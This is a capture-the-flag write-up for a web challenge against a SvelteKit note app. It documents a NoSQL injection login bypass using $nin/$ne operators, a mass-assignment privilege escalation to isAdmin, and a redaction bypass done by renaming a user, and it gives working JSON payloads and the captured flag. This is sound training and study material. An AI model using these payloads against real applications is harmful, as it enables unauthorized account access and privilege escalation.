# NOSQL-INjection

## Facts

- Category: Web
- App: SvelteKit note app named IndigoNotes
- Gateway: `https://challenges.cncc-2026.xyz/26`
- Live instance during solve: `http://boss-1cbb87c25.cncc-2026.xyz`
- Curl is blocked by user-agent, so use a browser-like `User-Agent`.

## Vulnerabilities

1. `/api/login` accepts JSON operators in the password/username fields.
2. `/api/profile` has mass assignment and lets the current user update fields
   such as `username` and `isAdmin`.
3. `/api/users` redacts the hidden flag user by username. Renaming that user
   bypasses the redaction while keeping the `flag` field on the record.

## Exploit Chain

1. Log in as the hidden user with NoSQL injection by excluding the known users:

```json
{"username":{"$nin":["janedoe","notadmin","dennieisdaneth"]},"password":{"$ne":null}}
```

2. Patch the hidden profile to become admin and rename it:

```json
{"username":"visiblehuh","name":"System Account","email":"system@indigonotes.io","isAdmin":true,"status":"active"}
```

3. Log in as `visiblehuh` with `{"$ne":null}` as the password filter.
4. Request `/api/users`; the renamed hidden record is no longer redacted and
   includes the flag.

## Flag

```text
MPTC{mforst3r1ng_n0sql_1nj3ct10n_in_2026_97745cd52}
```
